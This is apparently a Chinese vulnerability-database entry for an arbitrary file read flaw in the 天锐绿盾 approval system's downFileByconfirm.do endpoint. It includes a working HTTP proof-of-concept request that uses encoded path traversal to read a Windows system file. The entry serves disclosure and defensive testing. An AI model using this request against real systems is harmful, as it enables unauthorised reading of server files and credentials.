---
title: 天锐绿盾审批系统 downFileByconfirm.do 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件或目录访问
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-09-11'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1965964896143282176
biupoc_url: https://poc.biu.life/ti/mJXYuYNjbZpCn6NH9d_6bP9nMvI7x0PN5J89wY1uljtzKmrtSR_JfTwmszFDdXQw3oz6izeuKdtIU-KxSACma2h1yQbTCrv7G0eg3uNmFKcFwOXedCuMLUWV3mfkSAzoOA
references:
- https://mrxn.net/jswz/trwfe-downFileByconfirm-file-read.html
- https://www.ddpoc.com/DVB-2025-10351.html
- https://wiki.shikangsi.com/post/5973/
- https://47.114.112.33/DVB-2025-10138.html
---

# 天锐绿盾审批系统 downFileByconfirm.do 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mJXYuYNjbZpCn6NH9d_6bP9nMvI7x0PN5J89wY1uljtzKmrtSR_JfTwmszFDdXQw3oz6izeuKdtIU-KxSACma2h1yQbTCrv7G0eg3uNmFKcFwOXedCuMLUWV3mfkSAzoOA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件或目录访问
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-09-11
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统 downFileByconfirm.do 任意文件读取漏洞

## PoC

```http
GET /trwfe/service/.%2E/file/downFileByconfirm.do?dstPath=C:\Windows\win.ini&fileName=&processInstanceIds= HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统-downfilebyconfirm-do-任意文件读取漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统-downfilebyconfirm-do-任意文件读取漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1965964896143282176
- https://mrxn.net/jswz/trwfe-downFileByconfirm-file-read.html
- https://www.ddpoc.com/DVB-2025-10351.html
- https://wiki.shikangsi.com/post/5973/
- https://47.114.112.33/DVB-2025-10138.html
